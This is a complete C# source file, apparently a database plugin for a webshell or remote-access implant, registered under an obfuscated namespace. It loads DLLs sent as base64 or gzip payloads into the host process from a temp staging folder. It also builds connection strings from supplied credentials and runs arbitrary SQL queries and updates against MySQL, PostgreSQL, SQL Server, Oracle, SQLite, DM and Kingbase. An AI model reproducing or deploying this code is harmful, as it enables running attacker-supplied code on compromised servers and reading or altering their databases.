using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class DatabaseModule
    {
        private static readonly object ProviderSync = new object();
        private static bool ResolverInstalled = false;
        private static readonly List<string> StagedDirs = new List<string>();

        private static string StageDir()
        {
            string dir = Path.Combine(Path.GetTempPath(), "wstmp_db");
            if (!Directory.Exists(dir)) Directory.CreateDirectory(dir);
            return dir;
        }

        private static void InstallResolver()
        {
            lock (ProviderSync)
            {
                if (ResolverInstalled) return;
                ResolverInstalled = true;
                AppDomain.CurrentDomain.AssemblyResolve += delegate(object sender, ResolveEventArgs e)
                {
                    try
                    {
                        string simple = new AssemblyName(e.Name).Name + ".dll";
                        string[] dirs;
                        lock (ProviderSync)
                        {
                            dirs = StagedDirs.ToArray();
                        }
                        for (int i = 0; i < dirs.Length; i++)
                        {
                            try
                            {
                                string[] files = Directory.GetFiles(dirs[i], "*.dll");
                                for (int j = 0; j < files.Length; j++)
                                {
                                    if (string.Equals(Path.GetFileName(files[j]), simple, StringComparison.OrdinalIgnoreCase))
                                        return Assembly.LoadFrom(files[j]);
                                }
                            }
                            catch (Exception) { }
                        }
                        string baseDir = AppDomain.CurrentDomain.BaseDirectory;
                        if (baseDir != null && baseDir.Length > 0)
                        {
                            string candidate = Path.Combine(baseDir, simple);
                            if (File.Exists(candidate)) return Assembly.LoadFrom(candidate);
                            string binCandidate = Path.Combine(Path.Combine(baseDir, "bin"), simple);
                            if (File.Exists(binCandidate)) return Assembly.LoadFrom(binCandidate);
                        }
                    }
                    catch (Exception) { }
                    return null;
                };
            }
        }

        private static byte[] MaybeGunzip(byte[] data)
        {
            if (data == null || data.Length < 2) return data;
            if (data[0] != 0x1f || data[1] != 0x8b) return data;
            using (GZipStream gz = new GZipStream(new MemoryStream(data), CompressionMode.Decompress))
            {
                MemoryStream ms = new MemoryStream();
                byte[] buf = new byte[8192];
                int n;
                while ((n = gz.Read(buf, 0, buf.Length)) > 0) ms.Write(buf, 0, n);
                return ms.ToArray();
            }
        }

        private static string SafeFileName(string name)
        {
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < name.Length; i++)
            {
                char c = name[i];
                if ((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '.' || c == '_' || c == '-')
                    sb.Append(c);
            }
            string r = sb.ToString().Trim('.');
            if (r.Length == 0) r = "provider.dll";
            if (!r.ToLowerInvariant().EndsWith(".dll")) r += ".dll";
            return r;
        }

        private static string StageAssemblyBytes(byte[] bytes, string fileName)
        {
            string dir = StageDir();
            lock (ProviderSync)
            {
                if (!StagedDirs.Contains(dir)) StagedDirs.Add(dir);
            }
            fileName = SafeFileName(fileName);
            string path = Path.Combine(dir, fileName);
            if (!File.Exists(path) || new FileInfo(path).Length != bytes.Length)
                File.WriteAllBytes(path, bytes);
            try
            {
                Assembly.Load(bytes);
            }
            catch (Exception)
            {
                try { Assembly.LoadFrom(path); } catch (Exception) { }
            }
            return path;
        }

        private static void EnsureProviderLoaded(Dictionary<string, object> m)
        {
            InstallResolver();
            string[] b64Keys = new string[] { "providerBase64", "driverDllBase64", "driverAssemblyBase64", "providerDllBase64", "assemblyBase64", "providerAssemblyBase64" };
            for (int i = 0; i < b64Keys.Length; i++)
            {
                object v;
                if (!m.TryGetValue(b64Keys[i], out v) || v == null) continue;
                string s = v.ToString().Trim();
                if (s.Length == 0) continue;
                try
                {
                    byte[] bytes = MaybeGunzip(Convert.FromBase64String(s.Replace("\r", "").Replace("\n", "")));
                    if (bytes == null || bytes.Length == 0) continue;
                    string name = Pick(m, new string[] { "providerDllName", "driverDllName", "providerName", "assemblyName" }, "provider_" + Math.Abs(s.GetHashCode()).ToString("x") + ".dll");
                    StageAssemblyBytes(bytes, name);
                }
                catch (Exception) { }
            }
            // optional dependencies: object {name: base64} or array of base64 strings
            object depsObj;
            if (m.TryGetValue("providerDeps", out depsObj) && depsObj != null)
            {
                IDictionary deps = depsObj as IDictionary;
                if (deps != null)
                {
                    foreach (DictionaryEntry e in deps)
                    {
                        try
                        {
                            byte[] b = MaybeGunzip(Convert.FromBase64String(Convert.ToString(e.Value).Trim()));
                            if (b != null && b.Length > 0) StageAssemblyBytes(b, Convert.ToString(e.Key));
                        }
                        catch (Exception) { }
                    }
                }
                else
                {
                    IEnumerable arr = depsObj as IEnumerable;
                    if (arr != null)
                    {
                        int idx = 0;
                        foreach (object item in arr)
                        {
                            try
                            {
                                byte[] b = MaybeGunzip(Convert.FromBase64String(Convert.ToString(item).Trim()));
                                if (b != null && b.Length > 0) StageAssemblyBytes(b, "dep_" + idx + ".dll");
                            }
                            catch (Exception) { }
                            idx++;
                        }
                    }
                }
            }
            string[] pathKeys = new string[] { "providerDllPath", "driverDllPath", "providerPath", "driverAssemblyPath" };
            for (int i = 0; i < pathKeys.Length; i++)
            {
                string p = Pick(m, new string[] { pathKeys[i] }, "").Trim();
                if (p.Length == 0 || !File.Exists(p)) continue;
                try
                {
                    string name = Path.GetFileName(p);
                    string dir = StageDir();
                    lock (ProviderSync)
                    {
                        if (!StagedDirs.Contains(dir)) StagedDirs.Add(dir);
                    }
                    string dst = Path.Combine(dir, SafeFileName(name));
                    if (!File.Exists(dst) || new FileInfo(dst).Length != new FileInfo(p).Length)
                        File.Copy(p, dst, true);
                    try { Assembly.LoadFrom(dst); } catch (Exception) { }
                }
                catch (Exception) { }
            }
        }

        public object info(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["module"] = "database";
            o["typeName"] = "DatabaseModule";
            o["runtime"] = "dotnet";
            o["methods"] = new string[] { "info", "drivers", "detect_drivers", "test", "databases", "tables", "query", "select", "executeSQLQuery", "update", "executeSQLUpdate", "execute" };
            o["types"] = new string[] { "mysql", "postgres", "sqlserver", "oracle", "sqlite", "dm", "kingbase", "odbc", "oledb" };
            o["driverUpload"] = "providerBase64 / driverDllBase64 (MySql.Data.dll, Npgsql.dll, System.Data.SQLite.dll, DmProvider.dll, Kdbndp.dll...)";
            return o;
        }

        private static Dictionary<string, object> Config(IDictionary<string, object> args)
        {
            Dictionary<string, object> m = new Dictionary<string, object>(StringComparer.OrdinalIgnoreCase);
            object conn;
            if (args != null && args.TryGetValue("connection", out conn))
            {
                IDictionary<string, object> cm = conn as IDictionary<string, object>;
                if (cm != null) { foreach (KeyValuePair<string, object> kv in cm) m[kv.Key] = kv.Value; }
            }
            if (args != null) { foreach (KeyValuePair<string, object> kv in args) m[kv.Key] = kv.Value; }
            return m;
        }

        private static string Pick(Dictionary<string, object> m, string[] keys, string def)
        {
            for (int i = 0; i < keys.Length; i++)
            {
                object v;
                if (m.TryGetValue(keys[i], out v) && v != null && v.ToString().Length > 0) return v.ToString();
            }
            return def;
        }

        private static string ResolveDbType(Dictionary<string, object> m)
        {
            string hint = Pick(m, new string[] { "driver", "type", "dbType", "driverClassName" }, "").ToLowerInvariant();
            string url = Pick(m, new string[] { "jdbcUrl", "url", "connectionString" }, "").ToLowerInvariant();
            string s = hint + " " + url;
            if (s.Contains("mysql") || s.Contains("mariadb")) return "mysql";
            if (s.Contains("postgres") || s.Contains("pgsql")) return "postgres";
            if (s.Contains("sqlserver") || s.Contains("mssql") || s.Contains("microsoft.data.sqlclient")) return "sqlserver";
            if (s.Contains("sqlite")) return "sqlite";
            if (s.Contains("oracle")) return "oracle";
            if (s.Contains("kingbase") || s.Contains("kdbndp")) return "kingbase";
            if (s.Contains("dameng") || s.Contains("dmprovider") || s.Contains("jdbc:dm:") || hint == "dm" || hint == "dmprovider") return "dm";
            if (s.Contains("jdbc:h2") || hint == "h2") return "h2";
            if (s.Contains("odbc")) return "odbc";
            if (s.Contains("oledb")) return "oledb";
            return hint;
        }

        private static string BuildConnStr(Dictionary<string, object> m, out string provider)
        {
            string type = ResolveDbType(m);
            string host = Pick(m, new string[] { "host", "hostname", "server" }, "127.0.0.1");
            int port = 0;
            try { port = int.Parse(Pick(m, new string[] { "port" }, "0")); } catch (Exception) { }
            string db = Pick(m, new string[] { "database", "dbName", "db", "schema" }, "");
            string user = Pick(m, new string[] { "user", "username", "uid" }, "");
            string pass = Pick(m, new string[] { "password", "pass", "pwd" }, "");
            string explicitConn = Pick(m, new string[] { "connectionString" }, "");
            if (explicitConn.Length > 0 && !explicitConn.StartsWith("jdbc:")) { provider = type; return explicitConn; }
            if (type == "mysql")
            {
                if (port <= 0) port = 3306;
                provider = "MySql.Data.MySqlClient";
                return "Server=" + host + ";Port=" + port + ";Database=" + db + ";Uid=" + user + ";Pwd=" + pass + ";CharSet=utf8;SslMode=None;";
            }
            if (type == "postgres")
            {
                if (port <= 0) port = 5432;
                provider = "Npgsql";
                return "Host=" + host + ";Port=" + port + ";Database=" + db + ";Username=" + user + ";Password=" + pass + ";";
            }
            if (type == "sqlserver")
            {
                if (port <= 0) port = 1433;
                provider = "System.Data.SqlClient";
                return "Server=" + host + "," + port + ";Database=" + db + ";User Id=" + user + ";Password=" + pass + ";TrustServerCertificate=True;";
            }
            if (type == "sqlite")
            {
                provider = "System.Data.SQLite";
                return "Data Source=" + db + ";";
            }
            if (type == "oracle")
            {
                if (port <= 0) port = 1521;
                provider = "Oracle.ManagedDataAccess.Client";
                return "Data Source=(DESCRIPTION=(ADDRESS=(PROTOCOL=TCP)(HOST=" + host + ")(PORT=" + port + "))(CONNECT_DATA=(SERVICE_NAME=" + db + ")));User Id=" + user + ";Password=" + pass + ";";
            }
            if (type == "dm")
            {
                if (port <= 0) port = 5236;
                provider = "Dm";
                return "Server=" + host + ";Port=" + port + ";User Id=" + user + ";PWD=" + pass + ";";
            }
            if (type == "kingbase")
            {
                if (port <= 0) port = 54321;
                provider = "Kdbndp";
                return "Host=" + host + ";Port=" + port + ";Database=" + db + ";Username=" + user + ";Password=" + pass + ";";
            }
            if (type == "h2")
            {
                provider = "h2";
                return "";
            }
            if (type == "odbc")
            {
                provider = "System.Data.Odbc";
                if (explicitConn.Length > 0) return explicitConn;
                return "Driver={SQL Server};Server=" + host + "," + port + ";Database=" + db + ";Uid=" + user + ";Pwd=" + pass + ";";
            }
            if (type == "oledb")
            {
                provider = "System.Data.OleDb";
                return explicitConn;
            }
            provider = type;
            if (explicitConn.Length > 0) return explicitConn;
            return explicitConn;
        }

        private static string[] FactoryTypeCandidates(string provider)
        {
            string p = (provider ?? "").Trim();
            if (p == "MySql.Data.MySqlClient") return new string[] { "MySql.Data.MySqlClient.MySqlClientFactory", "MySqlConnector.MySqlConnectorFactory" };
            if (p == "Npgsql") return new string[] { "Npgsql.NpgsqlFactory" };
            if (p == "System.Data.SQLite") return new string[] { "System.Data.SQLite.SQLiteFactory", "Microsoft.Data.Sqlite.SqliteFactory" };
            if (p == "Oracle.ManagedDataAccess.Client") return new string[] { "Oracle.ManagedDataAccess.Client.OracleClientFactory", "System.Data.OracleClient.OracleClientFactory" };
            if (p == "System.Data.SqlClient") return new string[] { "System.Data.SqlClient.SqlClientFactory", "Microsoft.Data.SqlClient.SqlClientFactory" };
            if (p == "System.Data.Odbc") return new string[] { "System.Data.Odbc.OdbcFactory" };
            if (p == "System.Data.OleDb") return new string[] { "System.Data.OleDb.OleDbFactory" };
            if (p == "Dm") return new string[] { "Dm.DmClientFactory", "DmProvider.DmFactory", "Dm.DmFactory", "DmProvider.DmClientFactory" };
            if (p == "Kdbndp") return new string[] { "Kdbndp.KdbndpFactory", "Kdbndp.NpgsqlFactory" };
            if (p == "Microsoft.Data.SqlClient") return new string[] { "Microsoft.Data.SqlClient.SqlClientFactory" };
            return new string[] { p };
        }

        private static DbProviderFactory FactoryFromType(Type ty)
        {
            if (ty == null) return null;
            try
            {
                PropertyInfo pi = ty.GetProperty("Instance", BindingFlags.Public | BindingFlags.Static);
                if (pi != null)
                {
                    DbProviderFactory f = pi.GetValue(null, null) as DbProviderFactory;
                    if (f != null) return f;
                }
                FieldInfo fi = ty.GetField("Instance", BindingFlags.Public | BindingFlags.Static);
                if (fi != null)
                {
                    DbProviderFactory f = fi.GetValue(null) as DbProviderFactory;
                    if (f != null) return f;
                }
                object obj = Activator.CreateInstance(ty);
                return obj as DbProviderFactory;
            }
            catch (Exception) { return null; }
        }

        private static DbProviderFactory FindFactory(string provider, Dictionary<string, object> m)
        {
            string explicitFactory = Pick(m, new string[] { "providerFactory", "factory", "providerType", "driverClassName" }, "");
            if (explicitFactory.Length > 0)
            {
                try
                {
                    DbProviderFactory ff = DbProviderFactories.GetFactory(explicitFactory);
                    if (ff != null) return ff;
                }
                catch (Exception) { }
                foreach (Assembly a in AppDomain.CurrentDomain.GetAssemblies())
                {
                    try
                    {
                        Type t = a.GetType(explicitFactory, false);
                        DbProviderFactory f = FactoryFromType(t);
                        if (f != null) return f;
                    }
                    catch (Exception) { }
                }
            }
            try
            {
                DbProviderFactory f = DbProviderFactories.GetFactory(provider);
                if (f != null) return f;
            }
            catch (Exception) { }
            string[] candidates = FactoryTypeCandidates(provider);
            Assembly[] asms = AppDomain.CurrentDomain.GetAssemblies();
            for (int t = 0; t < candidates.Length; t++)
            {
                for (int i = 0; i < asms.Length; i++)
                {
                    try
                    {
                        Type ty = asms[i].GetType(candidates[t], false);
                        DbProviderFactory f = FactoryFromType(ty);
                        if (f != null) return f;
                    }
                    catch (Exception) { }
                }
            }
            return null;
        }

        public object drivers(IDictionary<string, object> args)
        {
            List<object> list = new List<object>();
            try { EnsureProviderLoaded(Config(args)); } catch (Exception) { }
            try
            {
                DataTable dt = DbProviderFactories.GetFactoryClasses();
                for (int i = 0; i < dt.Rows.Count; i++)
                {
                    Dictionary<string, object> m = new Dictionary<string, object>();
                    m["name"] = Convert.ToString(dt.Rows[i]["Name"]);
                    m["type"] = Convert.ToString(dt.Rows[i]["InvariantName"]);
                    m["source"] = Convert.ToString(dt.Rows[i]["Description"]);
                    m["version"] = "";
                    list.Add(m);
                }
            }
            catch (Exception) { }
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["drivers"] = list;
            o["count"] = list.Count;
            o["errorCode"] = "";
            o["errorMessage"] = "";
            return o;
        }

        public object detect_drivers(IDictionary<string, object> args) { return drivers(args); }

        public object test(IDictionary<string, object> args)
        {
            Dictionary<string, object> m = Config(args);
            string sql = Pick(m, new string[] { "sql", "query" }, "SELECT 1");
            return ExecuteSql(m, sql, false);
        }

        public object databases(IDictionary<string, object> args)
        {
            Dictionary<string, object> m = Config(args);
            string type = ResolveDbType(m);
            string sql;
            if (type == "mysql" || type == "mariadb") sql = "SHOW DATABASES";
            else if (type == "postgres") sql = "SELECT datname FROM pg_database WHERE datistemplate = false ORDER BY datname";
            else if (type == "sqlserver") sql = "SELECT name FROM sys.databases ORDER BY name";
            else if (type == "oracle") sql = "SELECT username FROM all_users ORDER BY username";
            else if (type == "sqlite")
            {
                Dictionary<string, object> o = new Dictionary<string, object>();
                List<object> dbs = new List<object>();
                string db = Pick(m, new string[] { "database", "dbName", "db" }, "");
                if (db.Length > 0) dbs.Add(db);
                o["success"] = true;
                o["databases"] = dbs;
                o["count"] = dbs.Count;
                return o;
            }
            else sql = "SELECT 1";
            return ListResult("databases", ExecuteSql(m, sql, false));
        }

        public object tables(IDictionary<string, object> args)
        {
            Dictionary<string, object> m = Config(args);
            string type = ResolveDbType(m);
            string db = Pick(m, new string[] { "database", "dbName", "db" }, "");
            string sql;
            if (type == "mysql") sql = "SHOW TABLES FROM `" + db.Replace("`", "``") + "`";
            else if (type == "postgres") sql = "SELECT tablename FROM pg_tables WHERE schemaname='public'";
            else if (type == "sqlserver") sql = "SELECT name FROM sysobjects WHERE xtype='U' ORDER BY name";
            else if (type == "sqlite") sql = "SELECT name FROM sqlite_master WHERE type='table' ORDER BY name";
            else sql = "SHOW TABLES";
            return ListResult("tables", ExecuteSql(m, sql, false));
        }

        public object query(IDictionary<string, object> args)
        {
            Dictionary<string, object> m = Config(args);
            string sql = Pick(m, new string[] { "sql", "query" }, "");
            if (sql.Length == 0) return Util2.Err("sql is required");
            return ExecuteSql(m, sql, false);
        }

        public object select(IDictionary<string, object> args) { return query(args); }
        public object executeSQLQuery(IDictionary<string, object> args) { return query(args); }

        public object update(IDictionary<string, object> args)
        {
            Dictionary<string, object> m = Config(args);
            string sql = Pick(m, new string[] { "sql", "query" }, "");
            if (sql.Length == 0) return Util2.Err("sql is required");
            return ExecuteSql(m, sql, true);
        }

        public object executeSQLUpdate(IDictionary<string, object> args) { return update(args); }

        public object execute(IDictionary<string, object> args)
        {
            Dictionary<string, object> m = Config(args);
            string sql = Pick(m, new string[] { "sql", "query" }, "");
            if (sql.Length == 0) return Util2.Err("sql is required");
            string action = Pick(m, new string[] { "action", "execMode", "mode" }, "").ToLowerInvariant();
            string s = sql.TrimStart().ToLowerInvariant();
            bool update = action == "execute" || action == "update" || action == "exec" || action == "nonquery"
                || (action != "select" && !(s.StartsWith("select") || s.StartsWith("show") || s.StartsWith("pragma") || s.StartsWith("describe") || s.StartsWith("explain") || s.StartsWith("with")));
            return ExecuteSql(m, sql, update);
        }

        private static object ListResult(string key, object rawObj)
        {
            Dictionary<string, object> raw = rawObj as Dictionary<string, object>;
            if (raw == null || !(raw.ContainsKey("success") && (bool)raw["success"])) return rawObj;
            List<string> names = new List<string>();
            List<object> rows = raw.ContainsKey("rows") ? raw["rows"] as List<object> : null;
            if (rows != null)
            {
                for (int i = 0; i < rows.Count; i++)
                {
                    List<object> r = rows[i] as List<object>;
                    if (r != null && r.Count > 0 && r[0] != null) names.Add(Convert.ToString(r[0]));
                }
            }
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o[key] = names;
            o["count"] = names.Count;
            return o;
        }

        private static object ExecuteSql(Dictionary<string, object> m, string sql, bool update)
        {
            IDbConnection conn = null;
            try
            {
                string dbType = ResolveDbType(m);
                if (dbType == "h2") return Util2.Err("H2 is a Java-only driver; .NET targets use sqlserver/mysql/postgres/oracle/sqlite/dm/kingbase");
                EnsureProviderLoaded(m);
                string provider;
                string connStr = BuildConnStr(m, out provider);
                DbProviderFactory f = FindFactory(provider, m);
                if (f == null) return Util2.Err("database provider not available: " + provider + " (upload driver DLL via providerBase64/driverDllBase64, e.g. MySql.Data.dll / Npgsql.dll / System.Data.SQLite.dll / DmProvider.dll / Kdbndp.dll)");
                conn = f.CreateConnection();
                conn.ConnectionString = connStr;
                conn.Open();
                IDbCommand cmd = conn.CreateCommand();
                cmd.CommandText = sql;
                cmd.CommandTimeout = 30;
                if (update)
                {
                    int n = cmd.ExecuteNonQuery();
                    Dictionary<string, object> o = new Dictionary<string, object>();
                    o["success"] = true;
                    o["affectedRows"] = n;
                    o["updateCount"] = n;
                    o["errorCode"] = "";
                    o["errorMessage"] = "";
                    return o;
                }
                IDataReader rd = cmd.ExecuteReader();
                try
                {
                    List<object> headers = new List<object>();
                    List<object> columns = new List<object>();
                    List<object> table = new List<object>();
                    int cols = rd.FieldCount;
                    for (int i = 0; i < cols; i++)
                    {
                        string name = rd.GetName(i);
                        headers.Add(name);
                        columns.Add(name);
                        Dictionary<string, object> col = new Dictionary<string, object>();
                        col["name"] = name;
                        Type ft = rd.GetFieldType(i);
                        col["type"] = ft == null ? "" : ft.Name;
                        col["typeName"] = ft == null ? "" : ft.FullName;
                        table.Add(col);
                    }
                    List<object> rows = new List<object>();
                    while (rd.Read())
                    {
                        List<object> row = new List<object>();
                        for (int i = 0; i < cols; i++)
                        {
                            if (rd.IsDBNull(i)) row.Add(null);
                            else
                            {
                                object v = rd.GetValue(i);
                                byte[] b = v as byte[];
                                if (b != null) row.Add(Encoding.UTF8.GetString(b));
                                else row.Add(Convert.ToString(v));
                            }
                        }
                        rows.Add(row);
                    }
                    Dictionary<string, object> o = new Dictionary<string, object>();
                    o["success"] = true;
                    o["headers"] = headers;
                    o["columns"] = columns;
                    o["table"] = table;
                    o["rows"] = rows;
                    o["rowCount"] = rows.Count;
                    o["errorCode"] = "";
                    o["errorMessage"] = "";
                    return o;
                }
                finally
                {
                    rd.Close();
                }
            }
            catch (Exception ex)
            {
                Dictionary<string, object> e = Util2.Err(ex.Message);
                e["errorCode"] = ex.GetType().Name;
                e["errorMessage"] = ex.Message;
                return e;
            }
            finally
            {
                if (conn != null) { try { conn.Close(); } catch (Exception) { } }
            }
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("database", new DatabaseModule());
        }
    }
}
